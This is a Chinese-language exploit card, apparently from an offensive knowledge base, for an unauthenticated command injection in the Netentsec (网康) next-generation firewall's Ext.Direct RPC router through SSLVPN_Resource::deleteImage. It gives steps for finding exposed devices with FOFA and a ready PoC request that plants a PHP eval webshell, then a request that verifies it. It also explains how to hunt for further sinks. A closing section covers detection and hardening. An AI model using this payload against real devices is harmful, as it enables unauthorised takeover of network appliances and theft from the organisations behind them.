---
id: web-php-rce-wangkang-ngfw-direct-rpc-command-injection
title: 网康下一代防火墙前台 RCE：未授权 Ext.Direct RPC 分发调用 SSLVPN_Resource::deleteImage 的 shell_exec 命令注入
type: scenario
domain: web
path: web/php/rce
technique: direct-rpc-method-dispatch-command-injection
tags:
- rce
- php
- command-injection
- direct-rpc
- firewall
- web-appliance
- unauth
- shell-exec
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V921
  verified_at: '2026-11-17T19:36:31+08:00'
  notes: 已对照原文核对：POC 请求体(/directdata/direct/router、action=SSLVPN_Resource、method=deleteImage、data 数组分号注入)、DirectController routerAction→Ext_Direct::run 的 factory/new $c/call_user_func_array 分发、Resource.php deleteImage 的 $cmd 拼接与 shell_exec 均与原文代码一致；4张图为表情包无技术信息；原文未给 CVE/版本，cve 与 affected_versions 留空正确；dedup 仅命中自身，其余为不同产品命令注入卡
url: /docs/web/php/rce/web-php-rce-wangkang-ngfw-direct-rpc-command-injection/
draft: false
kb_aliases:
- 网康 NGFW RCE
- directdata direct router
- Ext_Direct run 任意方法调用
- SSLVPN_Resource deleteImage
- 防火墙前台命令注入
- Ext.Direct RPC 未授权
---

## 一句话结论

网康下一代防火墙（NGFW）Web 管理界面的 `/directdata/direct/router` 是一个无需登录即可访问的 Ext.Direct 风格 RPC 分发端点，它接受请求 JSON 中任意 `action`（类名）、`method`（方法名）与 `data`（参数），直接 `new 类()` 后 `call_user_func_array` 调用目标方法；其中 `SSLVPN_Resource::deleteImage` 把 `data` 数组元素原样拼进 `/bin/rm -rf` 命令交给 `shell_exec` 执行，用分号分隔即可注入任意命令，在 Web 根目录写入 PHP webshell，构成前台未授权 RCE。

## 原理

- **Ext.Direct remoting 协议**：ExtJS 系产品常用 `/directdata/direct/router` 作为统一 RPC 入口，客户端在 JSON 里声明要调用的类（`action`）、方法（`method`）、参数（`data`）和事务号（`tid`），服务端据此反射调用。
- **分发实现没有白名单**：控制器 `Directdata_DirectController::routerAction` 把整个 request 交给 `Ext_Direct::run()`；`run()` 用 `Ext_Direct_Request::factory()` 解析出 `action`，`new $c()` 直接按用户给的字符串实例化该类，随后 `method_exists($dao, $r->getMethod())` 只判断方法是否存在，最后 `call_user_func_array(array($dao, $r->getMethod()), $r->getArguments())` 调用。整个链路没有登录校验、类/方法白名单或参数类型限制，任何带 public 非静态方法的类都能被外部触发。
- **危险 sink**：`SSLVPN_Resource`（`applications/Models/SSLVPN/Resource.php`）的 `deleteImage($params)` 先取 `$params = $params->data`，然后拼命令 `cd $imgPath \n /bin/rm -rf `，把 `data` 数组里每个元素直接追加到命令字符串末尾，最后 `shell_exec($cmd)` 执行；元素中含分号即被 shell 解释为第二条命令，实现命令注入。
- **为什么能打通**：RPC 分发器把“调用哪个类方法”完全交给攻击者，危险方法只是一个普通的 public 方法，从未预期被外部直接调用；攻击者只需在页面源码/部署目录中找到这类方法即可组合出完整利用链。Web 进程以 `apache` 用户运行且 Web 根目录可写，注入 `echo` 写文件即可落地 webshell。
- **前台含义**：该接口不要求登录态，攻击者从互联网侧直接 POST 即可，属于预认证漏洞。

## 触发条件

- 目标为网康下一代防火墙（NGFW）Web 管理界面，存在 `directdata` 模块与 `/directdata/direct/router` 路由（原文未给出具体受影响版本，以实际资产验证为准）。
- Web 根目录（实测 `/var/www/html`）对 Web 进程用户可写，便于写 webshell；不可写时仍可直接执行命令/反弹 shell。
- 设备管理界面可从攻击者位置访问。

## 利用步骤

1. 资产定位：FOFA 指纹 `app="网康科技-下一代防火墙"` 等测绘语法筛出暴露在公网的设备。
2. 直接向 `/directdata/direct/router` 发送 RPC 请求：`action` 填 `SSLVPN_Resource`，`method` 填 `deleteImage`，`data` 为数组，数组元素为“任意后缀名 + 分号 + 注入命令”。
3. 注入命令在 `/var/www/html/` 下写入 webshell（POC 中为 `test.php`），或直接反弹 shell。
4. 访问 `/test.php` 并 POST `a=system('id');` 验证，返回 `uid=48(apache)` 即确认 RCE。
5. 需要扩大战果时，在源码中搜索其他 `applications/Models` 下的类与 public 方法，用同一 RPC 信封逐个尝试（见变体与关联）。

## PoC

```http
POST /directdata/direct/router HTTP/1.1
Host: target

{
    "action": "SSLVPN_Resource",
    "method": "deleteImage",
    "data":[{
      "data":["/var/www/html/b.txt;echo '<?php @eval($_POST[a]);?>'>/var/www/html/test.php"]
    }],
    "type": "rpc",
    "tid": 17
}
```

```http
# 验证 webshell（若连接工具异常，也可直接作为命令执行通道）
POST /test.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

a=system('id');
```

```text
# 注入点等价代码（还原自目标）
$params = $params->data;
$cmd = "cd $imgPath \n /bin/rm -rf ";
foreach ($params as $img) { $cmd .= $img . ' '; }
shell_exec($cmd);
# 传入 "x;任意命令" 即执行任意命令
```

## 变体与关联

- 变体：分发器接受任意类名/方法名，凡 public 非静态方法内部存在命令执行、文件删除/写入、配置修改的操作都可能成为 sink；从部署目录 `applications/Models/**` 中 grep `class`、`shell_exec`、`system`、`unlink`、`fopen` 可继续扩展攻击面（本卡只收录已实测的 deleteImage 链）。
- 变体：Ext.Direct 协议本身带 `describe` 之类的方法自省能力，若目标允许，可先拿到类与方法清单再精确挑选 sink。
- 关联：同类“未授权分发器 + 产品方法 sink”的利用思路可参考 PHP 命令注入类卡片；Juniper J-Web 等网络设备 PHP 管理界面的历史 RCE 与本卡同属“设备 Web 管理面命令注入”族群。
- 边界：网关/WAF 对 `/directdata/direct/router` 做访问控制、固件已修复（删除路由或加白名单）、Web 目录不可写时，写马失败；但命令执行本身不依赖目录可写。

## 检测与防御

- 检测：审计 `/directdata/direct/router` 的请求体，关注 `action`/`method` 非常规组合、`data` 中出现 `;`、`|`、`$(`、反引号等命令拼接字符；监控 Web 根目录新出现的 `.php` 文件及 `shell_exec` 调用日志。
- 修复：升级到厂商修复版本；对 RPC 分发入口增加登录校验与类/方法白名单，只暴露必要的业务方法。
- 加固：管理界面不要直接暴露公网，限制来源 IP 或置于 VPN 后；Web 进程使用低权限用户并收紧 Web 根目录写权限；在 PHP 层对 `shell_exec` 等函数做禁用或严格参数转义（`escapeshellarg`）。
- 响应：发现写入的 webshell 后立即清理并排查横向移动；检查设备配置与账号是否被篡改。
